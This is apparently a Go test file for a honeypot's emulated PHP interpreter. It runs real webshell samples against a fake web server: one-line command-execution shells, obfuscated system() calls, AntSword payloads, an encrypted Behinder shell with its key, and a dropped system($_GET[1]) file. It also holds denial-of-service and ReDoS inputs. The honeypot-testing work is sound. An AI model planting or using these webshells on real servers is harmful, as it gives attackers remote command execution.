package php

import (
	"context"
	"os"
	"path/filepath"
	"strings"
	"testing"
	"time"

	"github.com/the-it-dept/honeypot/internal/testkit/raced"
	"github.com/the-it-dept/honeypot/internal/vfs"
)

// world is a small machine for scripts, whose shell knows a few commands.
func world() (Env, *[]string, *[]string) {
	at := time.Date(2026, 12, 24, 3, 4, 5, 0, time.UTC)
	t := vfs.NewTree(at)
	t.Dir("/tmp", os.ModeSticky|0o777, at)
	t.File("/etc/passwd", 0o644, at, "root:x:0:0:root:/root:/bin/bash\nwww-data:x:33:33:www-data:/var/www:/usr/sbin/nologin\n")
	t.File("/etc/shadow", 0o640, at, "root:*:20000:0:99999:7:::\n")
	over := vfs.NewOverlay(t.Freeze(), vfs.Limits{Bytes: 64 << 20, Nodes: 1000, Disk: 1 << 30})
	root := over.As(0, 0)
	root.Now = func() time.Time { return at }
	_ = root.MkdirAll("/var/www/html/uploads", 0o755)
	_ = root.Chown("/var/www/html/uploads", 33, 33)
	var ran, wrote []string
	www := over.As(33, 33)
	www.Now = root.Now
	return Env{Version: "8.3.6", FS: www, Script: "/var/www/html/uploads/s.php", Session: "/tmp/sess_a", Now: func() time.Time { return at },
		Get: &Array{}, Post: &Array{}, Cookie: &Array{}, Server: &Array{}, Uname: map[string]string{"a": "Linux node 6.8.0 x86_64", "s": "Linux"},
		Run: func(l string) (string, int) {
			ran = append(ran, l)
			switch {
			case strings.HasPrefix(l, "id"):
				return "uid=33(www-data)\n", 0
			case l == "two":
				return "one\ntwo  \n", 0
			}
			return "", 127
		},
		Wrote: func(p string, b []byte) { wrote = append(wrote, p+"="+string(b)) }, Dialled: func(string) {}, Info: func() string { return "PHP Version" }, Disk: func() (float64, float64) { return 2e12, 1e12 }}, &ran, &wrote
}

// The expected output was written by php 8.3 (the image php:8.3-cli-alpine, with display_errors off).
func TestAsPHP(t *testing.T) {
	l, _ := filepath.Glob("testdata/*.php")
	if len(l) == 0 {
		t.Fatal("no scripts")
	}
	for _, f := range l {
		src, _ := os.ReadFile(f)
		out, err := os.ReadFile(strings.TrimSuffix(f, ".php") + ".out")
		if err != nil {
			t.Fatal(err)
		}
		e, _, _ := world()
		r := Run(context.Background(), e, string(src))
		if r.Fault != "" {
			t.Errorf("%s stopped: %s", f, r.Fault)
		}
		got, want := strings.Split(r.Out, "\n"), strings.Split(string(out), "\n")
		bad := 0
		for i := range max(len(got), len(want)) {
			g, w := "(end)", "(end)"
			if i < len(got) {
				g = got[i]
			}
			if i < len(want) {
				w = want[i]
			}
			if g != w {
				t.Errorf("%s:%d\n got %q\nwant %q", f, i+1, g, w)
				if bad++; bad == 8 {
					break
				}
			}
		}
	}
}

const antSword = `@ini_set("display_errors", "0");@set_time_limit(0);$opdir=@ini_get("open_basedir");if($opdir) {$ocwd=dirname($_SERVER["SCRIPT_FILENAME"]);$oparr=preg_split(base64_decode("Lzt8Oi8="),$opdir);@array_push($oparr,$ocwd,sys_get_temp_dir());foreach($oparr as $item) {if(!@is_writable($item)){continue;};@chdir($tmdir);@rmdir($tmdir);break;};};;function asenc($out){return $out;};function asoutput(){$output=ob_get_contents();ob_end_clean();echo "6d"."3a";echo @asenc($output);echo "9b"."1c";}ob_start();try{$D=dirname($_SERVER["SCRIPT_FILENAME"]);if($D=="")$D=dirname($_SERVER["PATH_TRANSLATED"]);$R="{$D}	";if(substr($D,0,1)!="/"){foreach(range("C","Z")as $L)if(is_dir("{$L}:"))$R.="{$L}:";}else{$R.="/";}$R.="	";$u=(function_exists("posix_getegid"))?@posix_getpwuid(@posix_geteuid()):"";$s=($u)?$u["name"]:@get_current_user();$R.=php_uname();$R.="	{$s}";echo $R;;}catch(Exception $e){echo "ERROR://".$e->getMessage();};asoutput();die();`

const antCommand = `function asenc($out){return $out;};function asoutput(){$output=ob_get_contents();ob_end_clean();echo "aa"."bb";echo @asenc($output);echo "cc"."dd";}ob_start();try{$p=base64_decode(substr($_POST["p"],2));$s=base64_decode(substr($_POST["s"],2));$envstr=@base64_decode(substr($_POST["env"],2));$d=dirname($_SERVER["SCRIPT_FILENAME"]);$c=substr($d,0,1)=="/"?"-c \"{$s}\"":"/c \"{$s}\"";if(substr($d,0,1)=="/"){@putenv("PATH=".getenv("PATH").":/usr/local/sbin");}else{}if(!empty($envstr)){$envarr=explode("|||asline|||", $envstr);foreach($envarr as $v) {if (!empty($v)) {@putenv(str_replace("|||askey|||", "=", $v));}}}$r="{$p} {$c}";function fe($f){$d=explode(",",@ini_get("disable_functions"));if(empty($d)){$d=array();}else{$d=array_map('trim',array_map('strtolower',$d));}return(function_exists($f)&&is_callable($f)&&!in_array($f,$d));};function runcmd($c){$ret=0;$d=dirname($_SERVER["SCRIPT_FILENAME"]);if(fe('system')){@system($c,$ret);}elseif(fe('passthru')){@passthru($c,$ret);}else{$ret = 127;}return $ret;};$ret=@runcmd($r." 2>&1");print ($ret!=0)?"ret={$ret}":"";;}catch(Exception $e){echo "ERROR://".$e->getMessage();};asoutput();die();`

const antList = `$D="/var/www/html/";$F=@opendir($D);if($F==NULL){echo("ERROR:// Path Not Found Or No Permission!");}else{$M=NULL;$L=NULL;while($N=@readdir($F)){$P=$D."/".$N;$T=@date("Y-m-d H:i:s",@filemtime($P));@$E=substr(base_convert(@fileperms($P),10,8),-4);$R="	".$T."	".@filesize($P)."	".$E."
";if(@is_dir($P))$M.=$N."/".$R;else $L.=$N.$R;}echo $M.$L;@closedir($F);}`

// What shells do, one line of theirs at a time.
func TestShells(t *testing.T) {
	for name, c := range map[string]struct{ src, query, post, want string }{
		"backquotes":  {"<?=`$_GET[0]`?>", "0=id", "", "uid=33(www-data)\n"},
		"exec":        {`<?php exec($_GET['c'],$o); echo implode("\n",$o);`, "c=two", "", "one\ntwo"},
		"exec last":   {`<?php echo exec($_GET['c'], $o, $r), $r;`, "c=two", "", "two0"},
		"proc_open":   {`<?php $p=proc_open($_GET['c'],array(0=>array('pipe','r'),1=>array('pipe','w'),2=>array('pipe','w')),$pipes);echo stream_get_contents($pipes[1]);fclose($pipes[1]);proc_close($p);`, "c=id", "", "uid=33(www-data)\n"},
		"proc sh":     {`<?php $p=proc_open('/bin/sh -i',[['pipe','r'],['pipe','w']],$x);fwrite($x[0],"id\n");fclose($x[0]);while(!feof($x[1]))echo fgets($x[1]);`, "", "", "uid=33(www-data)\n"},
		"popen":       {`<?php $h=popen('id','r');while(!feof($h)){echo fread($h,1024);}pclose($h);`, "", "", "uid=33(www-data)\n"},
		"variable":    {`<?php $a="sys"."tem";$a($_REQUEST[x]);`, "", "x=id", "uid=33(www-data)\n"},
		"function":    {`<?php $_="{"^"<"; $f=$_GET['f']; $f($_GET['x']);`, "f=system&x=id", "", "uid=33(www-data)\n"},
		"callback":    {`<?php array_map($_GET['f'], array($_GET['x']));`, "f=system&x=id", "", "uid=33(www-data)\n"},
		"filter":      {`<?php array_filter(array($_GET['x']), 'sys'.'tem');`, "x=id", "", "uid=33(www-data)\n"},
		"eval":        {`<?php @eval($_POST['a']);?>`, "", "a=" + percentEncode(`echo md5("x");system('id');`), "9dd4e461268c8034f5c8564e155c67a6uid=33(www-data)\n"},
		"assert":      {`<?php $x=create_function('$a','return $a.$a;'); echo $x('b'); assert('print("c")');`, "", "", "bbc"},
		"class":       {`<?php class C{public $c;function __destruct(){} function run(){return shell_exec($this->c);}} $o=new C;$o->c=$_GET['c'];echo "<pre>".$o->run()."</pre>";`, "c=id", "", "<pre>uid=33(www-data)\n</pre>"},
		"post array":  {`<?php echo $_POST['a']['b'][1];`, "", "a[b][]=x&a[b][]=y", "y"},
		"antsword":    {`<?php @eval($_POST['ant']);?>`, "", "ant=" + percentEncode(antSword), "6d3a/var/www/html/uploads\t/\tLinux node 6.8.0 x86_64\twww-data9b1c"},
		"ant command": {`<?php @eval($_POST['ant']);?>`, "", "ant=" + percentEncode(antCommand) + "&p=xxaWQ=&s=xxaWQ=&env=xx", "aabbuid=33(www-data)\nccdd"},
		"ant list":    {`<?php @eval($_POST['ant']);?>`, "", "ant=" + percentEncode(antList), "./\t2026-12-24 03:04:05\t4096\t0755\n../\t2026-12-24 03:04:05\t4096\t0755\nuploads/\t2026-12-24 03:04:05\t4096\t0755\n"},
		"ant broken":  {`<?php @eval($_POST['ant']);?>`, "", "ant=" + percentEncode(`function asoutput(){$output=ob_get_contents();ob_end_clean();echo "a1";echo $output;echo "b2";}ob_start();echo "x";unknown_function();asoutput();`), "a1xb2"},
		"short off":   {"<? echo 1 ?>", "", "", "<? echo 1 ?>"},
	} {
		e, _, _ := world()
		e.Get, e.Post = Query(c.query), Query(c.post)
		e.Server.Set("SCRIPT_FILENAME", e.Script)
		r := Run(context.Background(), e, c.src)
		if r.Out != c.want {
			t.Errorf("%s\n got %q (%s)\nwant %q", name, r.Out, r.Fault, c.want)
		}
	}
}

func percentEncode(s string) string { return str(functions["rawurlencode"](&vm{Env: Env{}}, args{s})) }

// Behinder encrypts what it sends with the key in its shell.
func TestBehinder(t *testing.T) {
	const shell = `<?php
@error_reporting(0);
session_start();
    $key="e45e329feb5d925b";
	$_SESSION['k']=$key;
	session_write_close();
	$post=file_get_contents("php://input");
	if(!extension_loaded('openssl'))
	{
		$t="base64_"."decode";
		$post=$t($post."");
		for($i=0;$i<strlen($post);$i++) {
    			 $post[$i] = $post[$i]^$key[$i+1&15];
    			}
	}
	else
	{
		$post=openssl_decrypt($post, "AES128", $key);
	}
    $arr=explode('|',$post);
    $func=$arr[0];
    $params=$arr[1];
	class C{public function __invoke($p) {eval($p."");}}
    @call_user_func(new C(),$params);
?>`
	e, _, _ := world()
	in := Run(context.Background(), e, `<?php echo openssl_encrypt('assert|eval(base64_decode("'.base64_encode('@error_reporting(0);function main($content){$result = array();$result["status"] = base64_encode("success");$result["msg"] = base64_encode($content);$key = $_SESSION["k"];echo encrypt(json_encode($result),$key);}function encrypt($data,$key){return openssl_encrypt($data, "AES128", $key);}$content="aGk=";$content=base64_decode($content);main($content);').'"));', "AES128", "e45e329feb5d925b");`).Out
	e.Body = []byte(in)
	out := Run(context.Background(), e, shell)
	e.Body = nil
	e.Post.Set("r", out.Out)
	if got := Run(context.Background(), e, `<?php echo openssl_decrypt($_POST["r"], "AES128", "e45e329feb5d925b");`).Out; got != `{"status":"c3VjY2Vzcw==","msg":"aGk="}` {
		t.Errorf("%q, %+v", got, out)
	}
}

// Files that a shell writes are where the next request looks for them.
func TestFiles(t *testing.T) {
	e, _, wrote := world()
	e.Files = []File{{"f", "deep.php", "text/plain", []byte("<?php echo 2;")}, {"m[]", "a.txt", "", []byte("A")}, {"m[]", "b.txt", "", []byte("B")}}
	r := Run(context.Background(), e, `<?php
file_put_contents('x9.php', '<?php system($_GET[1]);'); echo 'ok';
if (move_uploaded_file($_FILES['f']['tmp_name'], $_FILES['f']['name'])) echo "up";
foreach ($_FILES['m']['name'] as $i => $n) copy($_FILES['m']['tmp_name'][$i], __DIR__ . "/" . $n);
$h = fopen("w.txt", "w"); fwrite($h, "one"); fputs($h, "two"); fclose($h); $h = fopen("w.txt", "a"); fwrite($h, "three"); fclose($h);
echo file_get_contents("w.txt"), filesize("w.txt"), implode(",", array_diff(scandir("."), [".", ".."]));
var_dump(file_put_contents("/etc/x", "1"), @file_get_contents("/etc/shadow"), is_writable("/etc"), is_writable("."), file_exists("nope"), unlink("a.txt"), file_exists("a.txt"));
echo file_get_contents("php://filter/convert.base64-encode/resource=w.txt"); include "deep.php"; include "data://text/plain;base64," . base64_encode("<?php echo 'inc';");`)
	want := "okuponetwothree11a.txt,b.txt,deep.php,w.txt,x9.phpbool(false)\nbool(false)\nbool(false)\nbool(true)\nbool(false)\nbool(true)\nbool(false)\nb25ldHdvdGhyZWU=2inc"
	if r.Out != want || r.Fault != "" {
		t.Errorf(" got %q (%s)\nwant %q", r.Out, r.Fault, want)
	}
	if got := strings.Join(*wrote, "|"); got != "/var/www/html/uploads/x9.php=<?php system($_GET[1]);|/var/www/html/uploads/deep.php=<?php echo 2;|/var/www/html/uploads/a.txt=A|/var/www/html/uploads/b.txt=B|/var/www/html/uploads/w.txt=onetwo|/var/www/html/uploads/w.txt=three" {
		t.Errorf("told of %q", got)
	}
}

func TestBounds(t *testing.T) {
	for _, src := range []string{
		"while(1){}", "while(1)echo 'aaaaaaaaaaaaaaaaaaaaaaaaaa';", "function f(){f();} f();", "$a='x';while(1)$a.=$a;", "$a=[];while(1)$a[]=$a;", "$a=str_repeat('a',8000000);$b=[];for($i=0;$i<99;$i++)$b[]=$a.$i;",
		"echo str_repeat('a', 999999999999);", strings.Repeat("(", 100000), strings.Repeat("eval('", 5000), "$x=" + strings.Repeat("[", 100000), strings.Repeat("{", 100000), "$f=function($f){$f($f);};$f($f);", "class A{const B=A::B;} echo A::B;",
		"$s=str_repeat('a',100000);for($i=0;$i<100000;$i++)$s=strrev($s);", "ob_start();while(1)ob_start();", "echo \"" + strings.Repeat("{$a[", 20000), "print_r(range(0, 1<<60));", "usort($GLOBALS, 'usort');", "$a=[1];$a[0]=$a;$a[0]=$a;var_dump($a);", "for($i=0;$i<1e9;$i++)preg_match('/(a+)+$/','" + strings.Repeat("a", 5000) + "b');", "eval(str_repeat('if(1){', 5000));",
		"preg_match('/(a?){900}b/', str_repeat('a', 4000000));", "preg_match_all('/a(.*b)?/', str_repeat('a', 4000000));", "preg_split('/a(.*b)?/', str_repeat('a', 4000000));",
		"preg_replace('/" + strings.Repeat("()", 4000) + "/', '', str_repeat('a', 100000));",
	} {
		e, _, _ := world()
		at := time.Now()
		r := Run(context.Background(), e, "<?php "+src)
		if d := time.Since(at); d > raced.Limit(4*time.Second) || len(r.Out) > maxOut {
			t.Errorf("%.40s: %v, %d bytes", src, d, len(r.Out))
		}
	}
}

// FuzzRun feeds it anything at all. It must end, in bounded time and space.
func FuzzRun(f *testing.F) {
	for _, s := range []string{"<?php echo 1+2*3;", "<?php if(isset($_GET['a'])){system($_GET['a']);}else{echo \"x$b{$c}\";}", "<?=`id`?>", "a<?php $a=array(1,'b'=>2);foreach($a as &$b)echo $b;", "<?php " + antSword, "<?php " + antCommand, "<?php " + antList, "<?php /* // # \" '", "<?php $a=<<<X\n a$b[1]\n X; class A{static $b=1;function c(){return $this->d;}} echo A::$b;", "<?php try{throw new Exception('a');}catch(Exception $e){}finally{}", "<?php $f=fn($x)=>$x; echo $f(1)??2?:3; [$a,$b]=[1,2]; $s='abc'; $s[1]='x'; $s.='d';", "<?php echo sprintf('%05.2f %\\'x9s',1,2),json_encode([1,[2]]),serialize([1]),print_r(unserialize('a:1:{i:0;i:1;}'),1);"} {
		f.Add(s)
	}
	for _, p := range []string{"testdata/language.php", "testdata/library.php"} {
		b, _ := os.ReadFile(p)
		for _, l := range strings.Split(string(b), "\n") {
			f.Add("<?php " + l)
		}
	}
	f.Fuzz(func(_ *testing.T, src string) {
		if len(src) > 8192 {
			return
		}
		e, _, _ := world()
		ctx, stop := context.WithTimeout(context.Background(), time.Second)
		defer stop()
		Run(ctx, e, src)
	})
}
